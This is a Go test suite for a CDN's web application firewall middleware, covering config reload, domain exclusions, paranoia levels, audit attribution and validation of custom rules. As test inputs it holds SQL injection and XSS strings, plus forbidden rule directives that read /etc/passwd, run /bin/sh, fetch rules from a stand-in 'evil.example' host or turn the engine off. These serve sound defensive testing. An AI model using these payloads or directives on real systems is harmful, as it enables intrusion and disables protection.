package waf

import (
	"errors"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/flaron-cdn/flaron/internal/analytics"
)

type mapDomainProvider map[string]DomainWAFConfig

func (m mapDomainProvider) WAFConfigForDomain(domain string) (DomainWAFConfig, bool) {
	c, ok := m[domain]
	return c, ok
}

func TestGlobalWAFConfigLiveReload(t *testing.T) {
	domains := mapDomainProvider{
		"protected.example.com": {Enabled: true, ParanoiaLevel: 1},
		"excluded.example.com":  {Enabled: true, ParanoiaLevel: 1},
	}

	mw, err := NewMiddleware(Config{DomainConfig: domains})
	if err != nil {
		t.Fatalf("NewMiddleware: %v", err)
	}
	handler := mw.Wrap(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
	}))

	doReq := func(host, path string) int {
		req := httptest.NewRequest(http.MethodGet, "https://"+host+path, nil)
		req.Host = host
		req.RemoteAddr = "203.0.113.10:12345"
		rec := httptest.NewRecorder()
		handler.ServeHTTP(rec, req)
		return rec.Code
	}

	// Baseline: SQLi blocked on both domains.
	if code := doReq("protected.example.com", "/?q=1+UNION+SELECT+password"); code != http.StatusForbidden {
		t.Fatalf("expected 403 baseline on protected, got %d", code)
	}
	if code := doReq("excluded.example.com", "/?q=1+UNION+SELECT+password"); code != http.StatusForbidden {
		t.Fatalf("expected 403 baseline on excluded, got %d", code)
	}

	// 1. Apply global config with per-domain exclusion + custom rule.
	err = mw.ApplyGlobalConfig(GlobalConfig{
		Configured:           true,
		GlobalEnabled:        true,
		DefaultParanoiaLevel: 2,
		Exclusions: []Exclusion{
			{Domain: "excluded.example.com", RuleIDs: []int{942100}, Reason: "SQL editor endpoint"},
		},
		CustomRules: []string{
			`SecRule REQUEST_URI "@contains /blocked-by-custom" "id:299001,phase:1,deny,status:403,nolog"`,
		},
	})
	if err != nil {
		t.Fatalf("ApplyGlobalConfig: %v", err)
	}

	// SQLi now allowed on excluded.example.com, still blocked on protected.example.com.
	if code := doReq("excluded.example.com", "/?q=1+UNION+SELECT+password"); code != http.StatusOK {
		t.Fatalf("expected 200 on excluded domain after rule 942100 exclusion, got %d", code)
	}
	if code := doReq("protected.example.com", "/?q=1+UNION+SELECT+password"); code != http.StatusForbidden {
		t.Fatalf("expected 403 on protected domain, got %d", code)
	}
	// Custom rule blocks matching path.
	if code := doReq("protected.example.com", "/blocked-by-custom"); code != http.StatusForbidden {
		t.Fatalf("expected 403 from custom SecRule, got %d", code)
	}

	// 2. Invalid custom rule returns error and preserves previous working engine.
	if err := mw.ApplyGlobalConfig(GlobalConfig{
		Configured:    true,
		GlobalEnabled: true,
		CustomRules:   []string{"SecRule INVALID_SYNTAX"},
	}); err == nil {
		t.Fatal("expected error on invalid custom rule")
	}
	if code := doReq("protected.example.com", "/blocked-by-custom"); code != http.StatusForbidden {
		t.Fatalf("expected previous engine preserved on failed reload, got %d", code)
	}

	// 3. Global master switch disabled -> bypasses WAF everywhere.
	if err := mw.ApplyGlobalConfig(GlobalConfig{
		Configured:    true,
		GlobalEnabled: false,
	}); err != nil {
		t.Fatalf("ApplyGlobalConfig disable: %v", err)
	}
	if code := doReq("protected.example.com", "/?q=1+UNION+SELECT+password"); code != http.StatusOK {
		t.Fatalf("expected 200 when GlobalEnabled=false, got %d", code)
	}
}

func TestWAFBlockedMarksAnalyticsSignal(t *testing.T) {
	domains := mapDomainProvider{
		"protected.example.com": {Enabled: true, ParanoiaLevel: 1},
	}
	mw, err := NewMiddleware(Config{DomainConfig: domains})
	if err != nil {
		t.Fatalf("NewMiddleware: %v", err)
	}
	eng := analytics.New(analytics.Config{NodeID: "edge-test"})
	handler := analytics.Middleware(eng, mw.Wrap(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/origin-403" {
			w.WriteHeader(http.StatusForbidden)
			return
		}
		w.WriteHeader(http.StatusOK)
	})))

	// 1. Origin 403 must NOT be attributed to WAF.
	reqOrigin := httptest.NewRequest(http.MethodGet, "https://protected.example.com/origin-403", nil)
	reqOrigin.Host = "protected.example.com"
	reqOrigin.RemoteAddr = "203.0.113.10:12345"
	recOrigin := httptest.NewRecorder()
	handler.ServeHTTP(recOrigin, reqOrigin)
	if recOrigin.Code != http.StatusForbidden {
		t.Fatalf("expected origin 403, got %d", recOrigin.Code)
	}

	// 2. Real WAF SQLi block MUST mark analytics WAFBlocked + RuleID.
	reqSQLi := httptest.NewRequest(http.MethodGet, "https://protected.example.com/?q=1+UNION+SELECT+password", nil)
	reqSQLi.Host = "protected.example.com"
	reqSQLi.RemoteAddr = "203.0.113.11:12345"
	recSQLi := httptest.NewRecorder()
	handler.ServeHTTP(recSQLi, reqSQLi)
	if recSQLi.Code != http.StatusForbidden {
		t.Fatalf("expected WAF 403, got %d", recSQLi.Code)
	}

	eng.Flush()
	buckets := eng.QueryFiltered(time.Now().Add(-time.Hour), time.Now().Add(time.Hour), analytics.Tier1Min, "protected.example.com")
	var totalWAFBlocks int64
	for _, b := range buckets {
		totalWAFBlocks += b.WAFBlocks
	}
	if totalWAFBlocks != 1 {
		t.Fatalf("expected exactly 1 WAF block (excluding origin 403), got %d", totalWAFBlocks)
	}

	events := eng.QuerySecurityEvents(analytics.SecurityEventFilter{Domain: "protected.example.com", Action: "waf_block"})
	if len(events) != 1 {
		t.Fatalf("expected 1 waf_block security event, got %d (%+v)", len(events), events)
	}
	if events[0].RuleID == "" {
		t.Fatalf("expected non-empty WAF rule ID on security event, got %+v", events[0])
	}
}

func TestWAF_NilGlobalConfigDefaultsEnabled(t *testing.T) {
	domains := mapDomainProvider{
		"protected.example.com": {Enabled: true, ParanoiaLevel: 1},
	}
	mw, err := NewMiddleware(Config{DomainConfig: domains, GlobalConfig: nil})
	if err != nil {
		t.Fatalf("NewMiddleware: %v", err)
	}
	handler := mw.Wrap(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
	}))
	req := httptest.NewRequest(http.MethodGet, "https://protected.example.com/?q=1+UNION+SELECT+password", nil)
	req.Host = "protected.example.com"
	req.RemoteAddr = "203.0.113.12:12345"
	rec := httptest.NewRecorder()
	handler.ServeHTTP(rec, req)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 when GlobalConfig is nil (default enabled), got %d", rec.Code)
	}
}

func TestValidateCustomRules_Sandboxing(t *testing.T) {
	forbidden := []struct {
		name string
		rule string
	}{
		{"Include directive", `Include /etc/passwd`},
		{"inspectFile operator", `SecRule ARGS "@inspectFile /bin/sh" "id:299010,phase:2,deny"`},
		{"pmFromFile operator", `SecRule ARGS "@pmFromFile /etc/passwd" "id:299011,phase:2,deny"`},
		{"ipMatchFromFile operator", `SecRule REMOTE_ADDR "@ipMatchFromFile /etc/hosts" "id:299012,phase:1,deny"`},
		{"SecAuditLog directive", `SecAuditLog /tmp/pwned.log`},
		{"SecAuditLogType directive", `SecAuditLogType HTTPS`},
		{"SecDebugLog directive", `SecDebugLog /tmp/debug.log`},
		{"SecRemoteRules directive", `SecRemoteRules key https://evil.example/rules.conf`},
		{"SecUnicodeMapFile directive", `SecUnicodeMapFile /etc/passwd 20127`},
		{"SecRuleEngine Off", `SecRuleEngine Off`},
		{"exec action", `SecRule REQUEST_URI "@contains /x" "id:299013,phase:1,deny,exec:/bin/sh"`},
		{"ctl ruleEngine", `SecRule REQUEST_URI "@contains /x" "id:299014,phase:1,pass,ctl:ruleEngine=Off"`},
		{"multiline continuation bypass", "SecRule ARGS \\\n \"@inspectFile /bin/sh\" \"id:299015,phase:2,deny\""},
	}
	for _, tc := range forbidden {
		t.Run(tc.name, func(t *testing.T) {
			if err := ValidateCustomRules([]string{tc.rule}); err == nil {
				t.Fatalf("expected ValidateCustomRules to reject %q, but it succeeded", tc.rule)
			}
		})
	}

	allowed := []string{
		`SecRule REQUEST_URI "@beginsWith /secret" "id:299020,phase:1,deny,status:403,nolog"`,
		`SecRuleRemoveById 942100`,
		`SecAction "id:299021,phase:1,pass,nolog"`,
	}
	if err := ValidateCustomRules(allowed); err != nil {
		t.Fatalf("expected safe custom rules to pass validation, got: %v", err)
	}
}

func TestWAF_PerDomainParanoiaLevelApplied(t *testing.T) {
	domains := mapDomainProvider{
		"pl1.example.com": {Enabled: true, ParanoiaLevel: 1},
		"pl3.example.com": {Enabled: true, ParanoiaLevel: 3},
	}
	// Custom rule that blocks only when tx.blocking_paranoia_level >= 3.
	mw, err := NewMiddleware(Config{
		DomainConfig: domains,
		GlobalConfig: &GlobalConfig{
			Configured:           true,
			GlobalEnabled:        true,
			DefaultParanoiaLevel: 1,
			CustomRules: []string{
				`SecRule TX:BLOCKING_PARANOIA_LEVEL "@ge 3" "id:299050,phase:1,deny,status:403,nolog"`,
			},
		},
	})
	if err != nil {
		t.Fatalf("NewMiddleware: %v", err)
	}
	handler := mw.Wrap(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
	}))

	// PL1 domain passes.
	req1 := httptest.NewRequest(http.MethodGet, "https://pl1.example.com/ok", nil)
	req1.Host = "pl1.example.com"
	req1.Header.Set(internalWAFPLHeader, "4") // spoof attempt must be ignored
	rec1 := httptest.NewRecorder()
	handler.ServeHTTP(rec1, req1)
	if rec1.Code != http.StatusOK {
		t.Fatalf("expected PL1 domain to pass (200), got %d", rec1.Code)
	}

	// PL3 domain triggers the PL>=3 rule.
	req3 := httptest.NewRequest(http.MethodGet, "https://pl3.example.com/ok", nil)
	req3.Host = "pl3.example.com"
	rec3 := httptest.NewRecorder()
	handler.ServeHTTP(rec3, req3)
	if rec3.Code != http.StatusForbidden {
		t.Fatalf("expected PL3 domain to be blocked (403), got %d", rec3.Code)
	}
}

type failingReader struct{}

func (failingReader) Read([]byte) (int, error) { return 0, errors.New("simulated body read failure") }
func (failingReader) Close() error             { return nil }

func TestWAF_FailClosedOnBodyReadErrorAndNoFilesLimit(t *testing.T) {
	domains := mapDomainProvider{
		"strict.example.com": {Enabled: true, ParanoiaLevel: 1},
	}
	mw, err := NewMiddleware(Config{
		DomainConfig:            domains,
		RequestBodyLimit:        1024,
		RequestBodyNoFilesLimit: 64,
	})
	if err != nil {
		t.Fatalf("NewMiddleware: %v", err)
	}
	reachedOrigin := false
	handler := mw.Wrap(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		reachedOrigin = true
		w.WriteHeader(http.StatusOK)
	}))

	// 1. Body read error must fail closed (never reach origin).
	reqErr := httptest.NewRequest(http.MethodPost, "https://strict.example.com/api", failingReader{})
	reqErr.Host = "strict.example.com"
	reqErr.Header.Set("Content-Type", "application/json")
	recErr := httptest.NewRecorder()
	handler.ServeHTTP(recErr, reqErr)
	if reachedOrigin || recErr.Code < 400 {
		t.Fatalf("expected fail-closed >=400 on body read error, got code=%d reachedOrigin=%v", recErr.Code, reachedOrigin)
	}

	// 2. Non-multipart body exceeding RequestBodyNoFilesLimit must fail with 413.
	reqBig := httptest.NewRequest(http.MethodPost, "https://strict.example.com/api", strings.NewReader(strings.Repeat("a", 128)))
	reqBig.Host = "strict.example.com"
	reqBig.ContentLength = -1 // chunked / unknown length
	reqBig.Header.Set("Content-Type", "application/json")
	recBig := httptest.NewRecorder()
	handler.ServeHTTP(recBig, reqBig)
	if reachedOrigin || recBig.Code != http.StatusRequestEntityTooLarge {
		t.Fatalf("expected 413 on oversized non-multipart body, got code=%d reachedOrigin=%v", recBig.Code, reachedOrigin)
	}

	// 3. Semicolon query param SQLi must be detected and blocked.
	reqSemi := httptest.NewRequest(http.MethodGet, "https://strict.example.com/?a=1;b=1+UNION+SELECT+password", nil)
	reqSemi.Host = "strict.example.com"
	recSemi := httptest.NewRecorder()
	handler.ServeHTTP(recSemi, reqSemi)
	if reachedOrigin || recSemi.Code != http.StatusForbidden {
		t.Fatalf("expected 403 on semicolon-delimited SQLi query param, got code=%d reachedOrigin=%v", recSemi.Code, reachedOrigin)
	}
}

type captureAuditLogger struct {
	entries []AuditEntry
}

func (c *captureAuditLogger) Log(entry AuditEntry) {
	c.entries = append(c.entries, entry)
}

func TestWAF_ReportsRealCRSRuleIDNotInternalSetupRule(t *testing.T) {
	domains := mapDomainProvider{
		"api.example.com": {Enabled: true, ParanoiaLevel: 2},
	}
	audit := &captureAuditLogger{}
	mw, err := NewMiddleware(Config{
		DomainConfig: domains,
		AuditLogger:  audit,
		GlobalConfig: &GlobalConfig{
			Configured:           true,
			GlobalEnabled:        true,
			DefaultParanoiaLevel: 1,
		},
	})
	if err != nil {
		t.Fatalf("NewMiddleware: %v", err)
	}
	eng := analytics.New(analytics.Config{NodeID: "edge-test"})
	handler := analytics.Middleware(eng, mw.Wrap(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
	})))

	// SQLi block must attribute rule 942100 (NOT internal setup rule 200011/200013).
	reqSQLi := httptest.NewRequest(http.MethodGet, "https://api.example.com/?q=1+UNION+SELECT+password", nil)
	reqSQLi.Host = "api.example.com"
	reqSQLi.RemoteAddr = "198.51.100.20:12345"
	recSQLi := httptest.NewRecorder()
	handler.ServeHTTP(recSQLi, reqSQLi)
	if recSQLi.Code != http.StatusForbidden {
		t.Fatalf("expected 403 on SQLi, got %d", recSQLi.Code)
	}

	// XSS block must attribute rule 941100 (NOT internal setup rule 200011/200013).
	reqXSS := httptest.NewRequest(http.MethodGet, "https://api.example.com/?x=%3Cscript%3Ealert(1)%3C/script%3E", nil)
	reqXSS.Host = "api.example.com"
	reqXSS.RemoteAddr = "198.51.100.21:12345"
	recXSS := httptest.NewRecorder()
	handler.ServeHTTP(recXSS, reqXSS)
	if recXSS.Code != http.StatusForbidden {
		t.Fatalf("expected 403 on XSS, got %d", recXSS.Code)
	}

	if len(audit.entries) != 2 {
		t.Fatalf("expected exactly 2 audit entries (SQLi + XSS, zero internal setup rules), got %d: %+v", len(audit.entries), audit.entries)
	}
	if audit.entries[0].RuleID != 942100 {
		t.Fatalf("expected SQLi audit rule ID 942100, got %d", audit.entries[0].RuleID)
	}
	if audit.entries[1].RuleID != 941100 {
		t.Fatalf("expected XSS audit rule ID 941100, got %d", audit.entries[1].RuleID)
	}

	eng.Flush()
	events := eng.QuerySecurityEvents(analytics.SecurityEventFilter{Domain: "api.example.com", Action: "waf_block"})
	if len(events) != 2 {
		t.Fatalf("expected 2 waf_block security events, got %d (%+v)", len(events), events)
	}
	gotIDs := map[string]bool{}
	for _, ev := range events {
		gotIDs[ev.RuleID] = true
		if ev.RuleID == "200011" || ev.RuleID == "200012" || ev.RuleID == "200013" {
			t.Fatalf("internal setup rule ID %q leaked into security analytics event: %+v", ev.RuleID, ev)
		}
	}
	if !gotIDs["942100"] || !gotIDs["941100"] {
		t.Fatalf("expected security event rule IDs 942100 and 941100, got %+v", gotIDs)
	}
}
